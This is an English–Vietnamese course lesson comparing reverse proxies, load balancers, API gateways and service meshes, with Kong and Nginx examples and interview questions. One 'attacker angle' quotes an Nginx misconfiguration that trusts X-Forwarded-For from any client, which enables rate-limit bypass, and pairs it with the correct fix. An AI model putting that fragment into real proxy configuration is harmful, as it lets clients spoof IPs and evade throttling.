<p>Once <code>03-rooms-backends.mjs</code> is running alongside your Docker Kong container (which you will launch in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">Lesson 0.2</a>), those <code>curl</code> commands will return <code>401 Unauthorized</code> without an <code>apikey</code> header, alternate <code>200</code> responses across both targets in <code>rooms-upstream</code>, and stamp standard rate-limit headers (<code>RateLimit-Limit</code>, <code>RateLimit-Remaining</code>, <code>RateLimit-Reset</code>, plus <code>Retry-After</code> on <code>429 Too Many Requests</code> as defined by RFC 6585).</p>

<h3>Attacker angles, real outage lesson, and picking the right layer</h3>
<p>Every layer you saw in Demos 1 and 2 also carries a specific security or operational lesson:</p>
<ul>
  <li><strong>Attacker angle 1 — Spoofing <code>X-Forwarded-For</code> against a misconfigured IP proxy:</strong> as Demo 2 Part A proved, if a proxy is <em>misconfigured</em> to trust <code>X-Forwarded-For</code> from any client (for example, setting <code>set_real_ip_from 0.0.0.0/0; real_ip_header X-Forwarded-For;</code> in Nginx or reading the header directly in custom code), an attacker just sends a different fake IP on every request and bypasses throttling completely. By contrast, default Nginx using <code>&#36;binary_remote_addr</code> reads the real TCP socket IP and cannot be spoofed this way. <em>Defense:</em> never combine <code>real_ip_header X-Forwarded-For;</code> with <code>set_real_ip_from 0.0.0.0/0;</code> — always pair <code>real_ip_header X-Forwarded-For;</code> (or the specific header your edge proxy sets) with <code>set_real_ip_from</code> restricted strictly to trusted upstream edge proxy IP ranges (such as Cloudflare), and enforce API quotas on a verified consumer identity (API key or JWT) at the gateway.</li>
  <li><strong>Attacker angle 2 — East–West lateral movement on a flat internal network:</strong> many student and early-stage projects guard the front door tightly but leave internal service-to-service ports completely unauthenticated ("castle-and-moat"). If an attacker exploits one minor bug (like an SSRF or a vulnerable side tool) to reach the internal subnet, they can call every internal API freely. In a real Service Mesh, mTLS certificates verify caller identity during the TLS handshake and explicit authorization policies block unauthorized pods with <code>403</code> (Demo 1 Line 8 only simulated that policy check with a header). Even without a full Service Mesh, start with private Docker networks, strict firewall rules and upstream mTLS/hop secrets (we practice this in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-2-4-acl-mtls">Lesson 2.4</a>).</li>
  <li><strong>Real-world outage lesson — Meta backbone config failure (04/10/2021):</strong> according to Meta&#39;s official engineering postmortem (<em>"More details about the October 4 outage"</em>, 05/10/2021), a routine maintenance command cut backbone connections, a buggy audit tool failed to block the command, and Meta&#39;s DNS servers automatically withdrew BGP route advertisements. The real operational lesson — which applies equally to shared infrastructure and shared gateway/mesh configurations — is that <strong>shared control-plane and network changes must pass automated validation (and the validation/audit tool itself must be tested), roll out incrementally rather than all at once, and always preserve an out-of-band management path</strong> so operators can still recover when the main network or control plane goes dark (explored further in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-1-diem-chet">Lesson 8.1</a>).</li>
</ul>

<p>Use this decision matrix to choose the minimum stack that solves your actual problem:</p>
<table>
  <thead>
    <tr><th>System size &amp; scenario</th><th>Recommended stack</th><th>Why NOT add more?</th></tr>
  </thead>
  <tbody>
    <tr><td>Single monolith on 1 VPS (e.g. cuongthai.com: Next.js + 1 Express backend)</td><td><strong>Plain Nginx</strong> (behind Cloudflare)</td><td>One backend does not need multi-service routing or a consumer plugin plane.</td></tr>
    <tr><td>3–8 services on Docker / VPS (e.g. LabFlow: Node.js + Spring Boot + Notification, or public Free/Pro API)</td><td><strong>API Gateway (Kong 3.9)</strong> with built-in upstream Load Balancing</td><td>Kong already handles reverse proxy + LB + auth + quotas; a Service Mesh would be massive overkill.</td></tr>
    <tr><td>5–20 services on Kubernetes with external API consumers</td><td><strong>Kubernetes Ingress / Gateway API</strong> powered by an <strong>API Gateway controller</strong> (e.g. Kong Ingress Controller)</td><td>Avoids running two separate North–South proxies while staying K8s-native.</td></tr>
    <tr><td>30+ multi-language microservices across multiple teams with strict compliance</td><td><strong>API Gateway (North–South)</strong> + <strong>Service Mesh — Istio / Linkerd (East–West)</strong></td><td>Now the team has enough scale to pay for sidecar CPU/RAM and mesh operations in exchange for automatic mTLS and uniform East–West control.</td></tr>
  </tbody>
</table>

<div class="pitfall co-tieu-de"><p><strong>Trap — stacking Reverse Proxy + API Gateway + Ingress + Service Mesh "to look like a Big Tech diagram."</strong> Every unnecessary proxy hop adds tail latency, consumes extra RAM on every node, and turns simple header bugs ("who stripped <code>Cache-Control</code> or altered <code>X-Forwarded-For</code>?") into a four-hop detective hunt. Follow the rule of minimum necessary layers: earn each layer with a real pain point first.</p></div>

<h3>How companies do it in production</h3>
<ul>
  <li><strong>Keep every edge and mesh config in Git with PR review:</strong> whether it is <code>nginx.conf</code>, <code>kong.yml</code> (via <code>decK</code>), Kubernetes <code>HTTPRoute</code> or Istio policies, nobody clicks changes directly in production.</li>
  <li><strong>Validate on staging first:</strong> run automated smoke tests through the exact same proxy/gateway stack in staging so broken strip-path rules or header rewrites never hit real users.</li>
  <li><strong>Never expose control planes to the public Internet:</strong> Kong&#39;s Admin API (<code>8001</code>/<code>8444</code> — bound to <code>127.0.0.1</code> by default) and mesh control planes stay strictly inside private management networks behind VPN and RBAC.</li>
  <li><strong>Bind quotas to revocable client credentials:</strong> give each mobile app, partner or internal consumer its own key or OAuth2 client rather than relying solely on IP allowlists that break behind NAT.</li>
  <li><strong>Measure p95 latency and 5xx per hop and per route:</strong> splitting metrics between edge proxy, API Gateway and upstream service lets on-call engineers tell immediately whether a spike in <code>502</code>/<code>504</code> came from the door or from one slow backend.</li>
  <li><strong>Write canary rollback criteria before shifting traffic:</strong> whether you shift 5% weight in Kong <code>upstream</code> targets, Gateway API <code>HTTPRoute</code>, or Istio, pre-agree on the exact 5xx/latency threshold that reverts weight to 0%.</li>
</ul>

<h3>What interviewers will ask</h3>
<ol>
  <li><strong>[Intern / Fresher] "A reverse proxy, a load balancer and an API gateway all forward HTTP requests — how do you tell them apart with a real example?"</strong>
    <br /><em>Model answer:</em> A reverse proxy hides internal servers and terminates HTTPS (e.g., splitting <code>/web</code> and <code>/api</code>); a load balancer spreads requests across identical copies of ONE service (<code>rooms-1</code>, <code>rooms-2</code>) and drops dead copies; an API Gateway routes across DIFFERENT services (<code>rooms</code> vs <code>bookings</code>) and enforces API policies like API key/JWT auth, per-consumer rate limiting and caching.
    <br /><em>Follow-up "why":</em> "Can one software product like Kong or Nginx play more than one of those roles at the same time?"
    <br /><em>Common mistake:</em> Treating "Load Balancer" and "API Gateway" as mutually exclusive hardware boxes instead of distinct logical roles that a tool like Kong can combine.</li>
  <li><strong>[Fresher → 1–2 years] "Nginx already has <code>proxy_pass</code>, <code>upstream</code> and <code>limit_req</code>. Why do teams still adopt Kong or AWS API Gateway?"</strong>
    <br /><em>Model answer:</em> Plain Nginx can actually rate-limit by header/API key using <code>limit_req_zone &#36;http_apikey</code> plus <code>map</code> and multiple zones, but it has no first-class consumer model — you have to maintain key-to-tier lists manually in <code>map</code>, write your own key validation, edit files and reload Nginx on changes, and bolt on custom Lua/services for native JWT checks or per-partner telemetry. An API Gateway provides consumers, key/JWT plugins (e.g. Kong <code>jwt</code> with <code>claims_to_verify: [exp]</code>), consumer-labeled metrics/logs, and — when backed by a database like PostgreSQL — hot key revocation via Admin API without editing config files (in DB-less mode you still update and reload <code>kong.yml</code> via <code>/config</code> or <code>kong reload</code>).
    <br /><em>Follow-up "why":</em> "What happens if two customers share one corporate NAT IP and you only use Nginx IP rate limiting?"
    <br /><em>Common mistake:</em> Saying "Nginx is too slow" or "Nginx can only rate-limit by IP" — Nginx is fast (Kong runs on OpenResty/Nginx) and can key <code>limit_req_zone</code> on headers; the real gap is native API consumer management.</li>
  <li><strong>[1–2 years] "If we already deploy Kubernetes Ingress, do we still need an API Gateway? And why did Kubernetes create Gateway API?"</strong>
    <br /><em>Model answer:</em> Standard Kubernetes <code>Ingress</code> only defines basic host/path/TLS routing, forcing every controller to invent non-portable annotations for auth or rate limits. <code>Gateway API</code> standardizes richer routing (header matching, weighted splits, role separation). Even so, full API management (consumers, keys, plans) still requires an API Gateway engine — which on K8s is often deployed directly as the Ingress/Gateway API controller (such as Kong Ingress Controller) rather than stacking two separate gateways.
    <br /><em>Follow-up "why":</em> "Does creating an <code>Ingress</code> YAML manifest route traffic by itself?"
    <br /><em>Common mistake:</em> Forgetting that <code>Ingress</code> is only a declarative spec — nothing routes until an Ingress Controller is running in the cluster.</li>
  <li><strong>[3+ years / System Design] "Our 40-service Kubernetes platform already runs Istio Service Mesh. Can we delete our API Gateway?"</strong>
    <br /><em>Model answer:</em> Usually no. Istio handles East–West service-to-service concerns (mTLS, SPIFFE identity, internal retries, telemetry), whereas an API Gateway handles North–South external API governance (consumer registries, per-partner API keys, OAuth2/OIDC onboarding, commercial rate plans, response caching, partner analytics). Even though Istio has an Ingress Gateway for basic entry routing, teams exposing rich public or partner APIs keep an API Gateway at the edge and let the Service Mesh govern internal traffic behind it.
    <br /><em>Follow-up "why":</em> "What fails if you route every East–West internal call back through the public API Gateway instead?"
    <br /><em>Common mistake:</em> Suggesting a Service Mesh for a small 3-service team or claiming Istio completely replaces API product management.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <ol>
    <li>Run <code>node chay/api-gateway-0-1-so-sanh/01-four-layers-in-action.mjs</code> and confirm all 8 lines print cleanly. Verify that Line 4 shows <code>lbCalls: 2 -&gt; 2</code> (Gateway blocked before LB) and Line 7 shows <code>meshRetries: 1</code>.</li>
    <li>Open <code>chay/api-gateway-0-1-so-sanh/01-four-layers-in-action.mjs</code>, add <code>'spiffe://labflow.internal/ns/dev/sa/unknown-pod'</code> temporarily to <code>ALLOWED_MESH_CALLERS</code>, re-run, observe Line 8 flip from <code>403</code> to <code>200</code>, then revert that edit so zero-trust blocking is restored.</li>
    <li>Run <code>node chay/api-gateway-0-1-so-sanh/02-nginx-limit-vs-gateway.mjs</code>, then add a third consumer <code>'key-vip-01'</code> with <code>limit: 10</code> inside <code>CONSUMERS</code> and send 3 requests from the same NAT IP <code>203.0.113.10</code> after <code>partner-free</code> is already rate-limited.</li>
    <li>Sketch (on paper or in your project <code>NOTES.md</code>) which of the 4 layers your own capstone project actually needs right now, and write 1 sentence defending why you are <em>not</em> adding a Service Mesh yet.</li>
  </ol>
  <p><strong>Done when:</strong> both Node scripts pass with exit code <code>0</code>, your added VIP consumer receives <code>HTTP 200</code> with <code>remaining=9, 8, 7</code> from the same NAT IP while <code>partner-free</code> stays at <code>429</code>, and you have written your 1-sentence architecture decision in <code>NOTES.md</code>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Reverse Proxy</span><span class="v">Edge server that hides internal backends, terminates TLS and forwards HTTP requests without managing API consumers.</span></div>
  <div class="kv"><span class="k">Load Balancer</span><span class="v">Traffic distributor that spreads requests across identical replicas of one service and skips unhealthy instances.</span></div>
  <div class="kv"><span class="k">API Gateway</span><span class="v">North–South API front door combining routing across many services with auth, per-consumer quotas, caching and observability.</span></div>
  <div class="kv"><span class="k">North–South traffic</span><span class="v">Requests crossing the outer boundary between external clients (web, mobile, partners) and your backend.</span></div>
  <div class="kv"><span class="k">East–West traffic</span><span class="v">Internal service-to-service calls traveling sideways inside your cluster or private network.</span></div>
  <div class="kv"><span class="k">Kubernetes Ingress &amp; Gateway API</span><span class="v">Declarative Kubernetes resources defining how external HTTP/HTTPS traffic enters a cluster, enforced by an Ingress/Gateway controller.</span></div>
  <div class="kv"><span class="k">Service Mesh (Sidecar &amp; Ambient)</span><span class="v">Infrastructure layer (Istio, Linkerd) automating East–West mTLS, retries and telemetry via per-Pod sidecars or Istio&#39;s sidecarless ambient mode (<code>ztunnel</code> + <code>waypoint</code>).</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li><strong>Four distinct jobs:</strong> Reverse Proxy guards and forwards HTTP at the edge; Load Balancer spreads load across identical replicas of one service; API Gateway manages North–South API policies across many services; Service Mesh secures and stabilizes East–West traffic inside the cluster.</li>
  <li><strong>Plain Nginx goes far for monoliths</strong> (like cuongthai.com) and can even limit by header/key using <code>map</code> + multiple <code>limit_req_zone</code> zones — but starts hurting when you need first-class consumer management, native JWT checks, consumer metrics/logs, or hot key revocation via Admin API without editing files (available in DB-backed gateways such as Kong + PostgreSQL; DB-less mode still updates and reloads <code>kong.yml</code> via <code>/config</code> or <code>kong reload</code>).</li>
  <li><strong>Kong OSS <code>kong:3.9</code> runs on OpenResty/Nginx</strong>, cleanly combining Reverse Proxy, upstream Load Balancing and API Gateway plugins in one declarative YAML file.</li>
  <li><strong>Kubernetes Ingress is only a YAML spec</strong> that relies on an Ingress Controller (note: community <code>kubernetes/ingress-nginx</code> ceased maintenance in 03/2026 — distinct from F5&#39;s NGINX Ingress Controller); <strong>Gateway API</strong> is its modern, standardized successor for richer cluster routing.</li>
  <li><strong>Istio and Linkerd solve East–West problems</strong> (automatic mTLS, workload identity, internal retries) via sidecar proxies — or sidecarless via Istio&#39;s ambient mode (stable since 1.24) — complementing an API Gateway at large scale rather than replacing it, and remaining overkill for small teams.</li>
  <li><strong>Earn every layer and guard shared changes:</strong> each extra proxy adds latency and RAM cost, and any shared infrastructure/config change needs automated validation (testing the validator too), incremental rollouts, and an out-of-band recovery path.</li>
</ul>

<a class="link-card" href="https://developer.konghq.com/gateway/" target="_blank" rel="noopener">
  <span class="lc-ico">🦍</span>
  <span class="lc-body"><span class="lc-title">Kong Gateway — Official Documentation</span><span class="lc-sub">Reference architecture for Kong services, routes, upstreams and plugins (note: covers latest releases up to 3.17; check OSS plugin scope for kong:3.9).</span></span>
</a>
<a class="link-card" href="https://developer.konghq.com/gateway/db-less-mode/" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">Kong Gateway — DB-less &amp; Declarative Configuration</span><span class="lc-sub">How declarative YAML (_format_version: "3.0") defines upstreams, services, routes and consumers without a database.</span></span>
</a>
<a class="link-card" href="https://microservices.io/patterns/apigateway.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Microservices.io — Pattern: API Gateway / BFF</span><span class="lc-sub">Classic architectural breakdown of why external clients talk to a gateway while internal services talk directly inside the boundary.</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc6585" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">IETF RFC 6585 — Additional HTTP Status Codes (429 Too Many Requests)</span><span class="lc-sub">The standard specification defining HTTP 429 and Retry-After used by proxies and API gateways to throttle traffic.</span></span>
</a>
<a class="link-card" href="https://engineering.fb.com/2021/10/05/networking-traffic/outage-details/" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">Meta Engineering — More details about the October 4 outage (2021)</span><span class="lc-sub">Official postmortem illustrating how one unchecked network-layer configuration change can isolate healthy services worldwide.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Mục 0 · Bài 0.1 · So sánh bốn tầng cổng vào và mạng nội bộ</span>
<h2>Reverse proxy, load balancer, API gateway và service mesh là bốn vai trò khác nhau — đặt cả bốn lên cùng một bản đồ</h2>
<p class="lead">Đi thực tập hay ngồi phỏng vấn backend, sớm muộn bạn cũng nghe bốn cái tên bị gọi lẫn vào nhau trong cùng một buổi thiết kế hệ thống: <strong>reverse proxy</strong> (máy chủ đại diện ngược), <strong>load balancer</strong> (bộ cân bằng tải), <strong>API gateway</strong> (cổng API) và <strong>service mesh</strong> (lưới dịch vụ). Vì cả bốn đều đứng nhận gói tin mạng rồi chuyển tiếp, người mới rất dễ nhầm — hoặc chồng thêm công cụ thừa cho dự án nhỏ. Bài này đặt cả bốn lên đúng một bản đồ đường đi request, chỉ rõ Nginx làm được tới đâu, vai trò của Ingress/Gateway API trong Kubernetes, Istio/Linkerd làm gì ở tầng trong, và chạy hai mô phỏng Node.js thật để bạn thấy ranh giới từng tầng bằng mắt.</p>

<h3>Đặt bốn khái niệm lên cùng một bản đồ: lưu lượng Bắc–Nam và Đông–Tây</h3>
<p>Ở bài <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-8-bat-dau-tai-day">Bắt đầu tại đây (1/2)</a>, ta đã ví backend như một toà nhà văn phòng có nhiều công ty. Giờ phóng to vào toà nhà đó, bạn sẽ thấy có đúng <strong>bốn vị trí trực khác nhau</strong>, mỗi vị trí trả lời một câu hỏi riêng:</p>
<div class="kv-grid">
  <div class="kv"><span class="k">🚧 Chốt bảo vệ ngoài sân = Reverse Proxy (máy chủ đại diện ngược)</span><span class="v">Che địa chỉ thật bên trong toà nhà, xử lý HTTPS/TLS (mã hoá đường truyền), phát tờ rơi tĩnh (tệp tĩnh) và tách khách đi sang sảnh Web hay sảnh API.</span></div>
  <div class="kv"><span class="k">🏢 Quầy lễ tân sảnh API = API Gateway (cổng API)</span><span class="v">Giữ cửa chính khu API (<strong>North–South traffic — lưu lượng Bắc–Nam</strong> từ ngoài vào trong): kiểm thẻ đối tác (API key/JWT), đặt cửa xoay giới hạn lượt gọi theo gói, rồi chỉ đường tới đúng công ty (<code>rooms</code> hay <code>bookings</code>).</span></div>
  <div class="kv"><span class="k">🛗 Người điều phối thang máy = Load Balancer (bộ cân bằng tải)</span><span class="v">Đứng trước <strong>nhiều bản sao giống hệt nhau của CÙNG MỘT service</strong> (ví dụ <code>rooms-1</code> và <code>rooms-2</code>). Bản sao nào rảnh thì dẫn vào, bản sao nào chết thì bỏ qua.</span></div>
  <div class="kv"><span class="k">📻 Đầu đọc thẻ từ &amp; bộ đàm từng phòng = Service Mesh (lưới dịch vụ)</span><span class="v">Đặt ngay cửa mọi phòng <strong>bên trong toà nhà</strong> (<strong>East–West traffic — lưu lượng Đông–Tây</strong> giữa các service với nhau): tự mã hoá mTLS (xác thực hai chiều), kiểm tra đúng phòng được phép gọi và tự thử lại khi rớt mạng thoáng qua.</span></div>
</div>

<p>Chìa khoá dễ nhớ nhất để không bao giờ lẫn bốn khái niệm này là nhìn vào <strong>hướng đi của request</strong>: <strong>lưu lượng Bắc–Nam (North–South)</strong> đi từ khách bên ngoài (trình duyệt, app điện thoại, đối tác) xuyên qua biên vào backend; còn <strong>lưu lượng Đông–Tây (East–West)</strong> đi ngang giữa các service nội bộ với nhau (ví dụ service Đặt lịch <code>bookings</code> hỏi service Phòng lab <code>rooms</code> xem phòng <code>Lab-A101</code> còn trống không). Reverse proxy, Ingress và API Gateway chuyên lo chiều <strong>Bắc–Nam</strong>; Service Mesh chuyên lo chiều <strong>Đông–Tây</strong>; còn Load Balancer xuất hiện ở cả hai nơi hễ một service có nhiều bản sao chạy song song.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/nginx/learn?lessonSlug=nginx-3-1-proxy-pass">Nginx 3.1 (proxy_pass và dấu gạch chéo)</a> và <a href="/courses/nginx/learn?lessonSlug=nginx-9-1-khoi-upstream">Nginx 9.1 (khối upstream và bốn cách chọn máy)</a>: cách reverse proxy viết lại đường dẫn bằng <code>proxy_pass</code> và chia request giữa các backend giống nhau theo round-robin, trọng số, <code>least_conn</code>, <code>ip_hash</code>. Cũng đã học ở <a href="/courses/networking-for-developers/learn?lessonSlug=netdev-10-1-l4-l7">Networking 10.1</a> và <a href="/courses/networking-for-developers/learn?lessonSlug=netdev-10-3-reverse-forward">Networking 10.3</a>: cân bằng tải L4/L7 và khác biệt forward/reverse proxy. Bài này không giảng lại các chỉ thị Nginx đó mà đặt cả bốn tầng lên cùng một bản đồ để bạn biết khi nào cần tầng nào.</p></div>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">1. Edge Reverse Proxy (proxy biên)</span><span class="lz-v">Từ Internet vào → kết thúc TLS, che IP nội bộ, tách <code>/web/*</code> sang frontend và <code>/api/*</code> sang API Gateway. Chỉ hiểu HTTP, không hiểu khái niệm khách hàng API (vd: Cloudflare, Nginx thuần).</span></div>
  <div class="lz-layer"><span class="lz-k">2. API Gateway (cổng Bắc–Nam)</span><span class="lz-v">Kiểm API key/JWT, áp hạn mức theo từng khách hàng (consumer), cắt tiền tố đường dẫn, cache phản hồi công khai, chia đường sang <strong>nhiều service khác nhau</strong> (<code>/api/rooms</code> vs <code>/api/bookings</code>) (vd: Kong 3.9, AWS API Gateway, Apigee).</span></div>
  <div class="lz-layer"><span class="lz-k">3. Load Balancer (cân bằng tải L4/L7)</span><span class="lz-v">Chia tải đều cho <strong>nhiều bản sao giống hệt nhau của MỘT service</strong> (<code>rooms-1</code>, <code>rooms-2</code>) và tự loại bản sao hỏng khỏi vòng quay (vd: AWS NLB/ALB, HAProxy, Nginx <code>upstream</code>, Kong <code>upstream</code>).</span></div>
  <div class="lz-layer"><span class="lz-k">4. Service Mesh (lưới dịch vụ Đông–Tây)</span><span class="lz-v">Proxy tầng trong cụm — truyền thống là sidecar đặt cạnh từng pod (<code>bookings-sidecar</code> ↔ <code>rooms-sidecar</code>), hoặc không sidecar ở chế độ ambient của Istio: tự bật mTLS, kiểm danh tính SPIFFE, tự thử lại (retry), timeout và lần vết nội bộ (vd: Istio, Linkerd).</span></div>
</div>

<table>
  <thead>
    <tr><th>Thành phần</th><th>Câu hỏi cốt lõi nó trả lời</th><th>Hướng lưu lượng</th><th>Nó soi vào thứ gì</th><th>Công cụ tiêu biểu</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Reverse Proxy</strong></td><td>Làm sao che máy chủ bên trong, kết thúc HTTPS và chuyển tiếp HTTP an toàn?</td><td>Bắc–Nam (Client → Server)</td><td>Host, đường dẫn URL, header HTTP, IP khách</td><td>Nginx, Caddy, Cloudflare proxy</td></tr>
    <tr><td><strong>Load Balancer</strong></td><td>Bản sao khoẻ mạnh nào của <em>cùng service này</em> sẽ nhận request kế tiếp?</td><td>Cả hai (đứng trước cụm bản sao)</td><td>L4 (IP/cổng TCP) hoặc L7 (đường dẫn/cookie HTTP) + kiểm sức khoẻ</td><td>HAProxy, AWS ALB/NLB, Nginx <code>upstream</code>, Kong <code>upstream</code></td></tr>
    <tr><td><strong>API Gateway</strong></td><td>Ai đang gọi API, họ thuộc gói nào, còn hạn mức không, và service nào xử lý đường dẫn này?</td><td>Bắc–Nam (Client ngoài → Nhiều service)</td><td>API key, nội dung JWT, hạn mức consumer, method/path/header</td><td>Kong Gateway, AWS API Gateway, Apigee, Spring Cloud Gateway</td></tr>
    <tr><td><strong>Service Mesh</strong></td><td>Làm sao các service nội bộ xác thực lẫn nhau, mã hoá đường truyền và tự phục hồi lỗi thoáng qua mà không phải viết lại code ở từng ngôn ngữ?</td><td>Đông–Tây (Service A → Service B trong cụm)</td><td>Danh tính service (mTLS/SPIFFE), mã lỗi HTTP/gRPC, retry, độ trễ</td><td>Istio (Envoy), Linkerd (<code>linkerd2-proxy</code>)</td></tr>
  </tbody>
</table>

<p><strong>Nếu dùng nhầm vai thì sao?</strong> Giả sử nhóm đồ án cho service <code>bookings</code> gọi sang <code>rooms</code> bằng cách đi vòng ngược ra ngoài rồi chui lại vào API Gateway công khai (gọi là <em>hairpin routing — đi vòng kẹp tóc</em>). Khi đó gọi nội bộ lại đốt mất hạn mức của khách ngoài, tốn thêm chặng mạng, và cứ sửa luật xác thực công khai là gãy luôn giao tiếp nội bộ. Ngược lại, nếu cố dùng Service Mesh thay cho API Gateway ở cửa ngoài: lưới dịch vụ không có sẵn khái niệm đối tượng consumer, cấp/thu hồi API key theo đối tác hay gói hạn mức Free/Pro. Mỗi tầng tồn tại vì ba tầng kia giải một bài toán khác.</p>

<h3>Nginx làm được tới đâu — và ranh giới chuyển sang API Gateway</h3>
<p>Nhiều bạn học xong khoá <a href="/courses/nginx">Nginx</a> sẽ thắc mắc rất đúng: <em>"Nginx đã có <code>proxy_pass</code>, có khối <code>upstream</code> cân bằng tải, có HTTPS, có nén gzip, lại có cả <code>limit_req</code> chặn lượt gọi — thế thì cần gì tới Kong?"</em> Câu trả lời thành thật là: <strong>Nginx thuần đi được xa hơn nhiều so với lời đồn — cho tới đúng ngày bạn phải quản lý khách dùng API (consumer) như một đối tượng có danh tính và gói cước riêng.</strong></p>

<div class="note-ct"><p><strong>Thực tế ngay tại cuongthai.com:</strong> cuongthai.com đang chạy <code>Cloudflare (DNS + proxy) → nginx → Docker Compose</code> trên MỘT VPS 6 GB RAM (frontend Next.js, backend Express + TypeScript, PostgreSQL qua Prisma, Redis). Vì chỉ có một backend Express, <strong>Nginx thuần ở cửa vào làm trọn vẹn việc HTTPS, định tuyến và proxy</strong> — dựng thêm Kong lúc này chỉ tốn thêm RAM vô ích. Cũng nên nhớ lỗi ở cổng vào vẫn phản ánh đúng trạng thái backend phía sau: ngày <strong>18/08/2026</strong>, khi dựng nhầm Dockerfile (nền Alpine/musl trong khi Prisma cần glibc), backend khởi động lại liên tục khiến Nginx ở cửa trả <strong>502 Bad Gateway khoảng bảy phút</strong>; còn <strong>Cloudflare cắt mọi request quá ~100–125 giây bằng mã 524</strong> (xem cách đọc 502/503/504/524 ở <a href="/courses/networking-for-developers/learn?lessonSlug=netdev-10-4-ma-loi-gateway">Networking 10.4</a>). Những sự cố đó không phải lỗi "thiếu Kong" mà là bản chất của mọi tầng cổng vào.</p></div>

<p>Nhìn tệp cấu hình Nginx thuần dưới đây — gọn đúng 20 dòng khi bạn chỉ cần tách đường, cân bằng tải và chặn theo IP <em>(đoạn này không chạy trên máy soạn vì không cài Nginx; lưu ý <code>&#36;binary_remote_addr</code> đọc IP kết nối TCP thật nên không giả được bằng <code>X-Forwarded-For</code> — Demo 2 bên dưới sẽ minh hoạ cả nhược điểm dùng chung IP NAT lẫn chuyện xảy ra khi một proxy bị cấu hình sai để tin <code>X-Forwarded-For</code> từ mọi client)</em>:</p>

<pre><code class="language-text"><span class="tok-comment"># nginx.conf — phần Nginx thuần làm rất tốt (proxy + upstream LB + giới hạn theo IP)</span>
<span class="tok-comment"># (chỉ để minh hoạ — không chạy trên máy soạn)</span>
events {}
http {
  limit_req_zone &#36;binary_remote_addr zone=ip_limit:10m rate=10r/m;

  upstream rooms_pool {
    server rooms-1:3001;
    server rooms-2:3002;
  }

  server {
    listen 80;
    location /web/ { proxy_pass http://web-frontend:3000; }
    location /api/rooms/ {
      limit_req zone=ip_limit burst=5 nodelay;
      proxy_pass http://rooms_pool/;
    }
  }
}</code></pre>

<p>Cấu hình 20 dòng đó cực kỳ chắc tay cho một ứng dụng web đơn lẻ hoặc hệ thống nội bộ nhỏ. Nhưng giờ thử đặt mình vào tình huống dự án LabFlow mở rộng cho nhiều khoa, app điện thoại và đối tác bên ngoài, rồi quản lý sản phẩm đặt ra bốn yêu cầu rất bình thường:</p>
<ol>
  <li><strong>Phân gói theo từng khách hàng API:</strong> "Cho <code>partner-free</code> gọi 2 lượt/phút, còn <code>partner-pro</code> gọi 5 lượt/phút, ngay cả khi cả hai cùng ngồi sau một địa chỉ IP NAT chung của trường đại học hay công ty." Thực ra <code>limit_req_zone</code> của Nginx thuần <em>vẫn nhận biến bất kỳ</em> (ví dụ <code>&#36;http_apikey</code>), và kết hợp khối <code>map</code> với nhiều zone có thể đếm theo header/khoá để tách gói Free/Pro — nhưng bạn phải tự khai danh sách khoá và gói thủ công trong <code>map</code>, tự kiểm và từ chối khoá sai, mỗi lần đổi phải sửa tệp rồi reload Nginx, và không có sẵn đối tượng <code>consumer</code>.</li>
  <li><strong>Kiểm chữ ký JWT một chỗ ở cửa:</strong> "Kiểm chữ ký JWT chuẩn RS256, chặn token hết hạn và truyền danh tính đã xác minh xuống service Node.js lẫn Spring Boot." Nginx mã nguồn mở không có chỉ thị kiểm JWT sẵn (tính năng đó chỉ có ở bản thương mại NGINX Plus hoặc tự viết bằng OpenResty/Lua). Cũng cần để ý chi tiết của plugin <code>jwt</code> trên Kong: mặc định plugin này <strong>không</strong> kiểm tra <code>exp</code> — bạn phải cấu hình rõ <code>config.claims_to_verify: [exp]</code> để chặn token hết hạn, và plugin chuyển xuống các <strong>header consumer</strong> của Kong (như <code>X-Consumer-ID</code> / <code>X-Consumer-Username</code>) chứ không tự tách mã người dùng tuỳ ý từ claim trong JWT.</li>
  <li><strong>Cấp và thu hồi khoá không cần sửa tay tệp cấu hình:</strong> "Khách A vừa làm lộ API key, thu hồi ngay khoá đó qua API mà không đụng tới tệp cấu hình chung hay reload toàn bộ tiến trình Nginx." Cần phân biệt rõ hai chế độ của Kong: thu hồi khoá nóng qua Admin API không cần sửa tệp chỉ có khi Kong chạy với <strong>cơ sở dữ liệu (PostgreSQL)</strong>. Ở <strong>chế độ DB-less</strong> (khoá này dùng để học trên máy), Admin API là chỉ đọc — muốn thu hồi khoá bạn vẫn phải sửa <code>kong.yml</code> rồi nạp lại cả tệp (qua <code>POST /config</code> hoặc <code>kong reload</code>).</li>
  <li><strong>Đo đạc theo từng đối tác (consumer):</strong> "Cho xem số lỗi <code>429</code> và độ trễ p95 tách riêng theo từng đối tác và từng route." Ở Kong OSS, plugin <code>prometheus</code> (khi bật <code>status_code_metrics: true</code> và <code>per_consumer: true</code> — lưu ý <code>status_code_metrics</code> mặc định là <code>false</code> ở Kong 3.x) gắn nhãn <code>consumer</code> vào bộ đếm request theo mã trạng thái nên bạn đếm được <code>429</code> theo đối tác trực tiếp từ metric, nhưng histogram độ trễ lại <strong>không</strong> tách theo consumer (để tránh bùng nổ số chuỗi thời gian) — vì vậy độ trễ p95 theo từng đối tác phải tính từ log có cấu trúc (<code>http-log</code> / <code>file-log</code>). Nginx thuần không có sẵn đối tượng consumer nên ngay cả việc gắn nhãn này cũng phải tự đấu nối thêm.</li>
</ol>
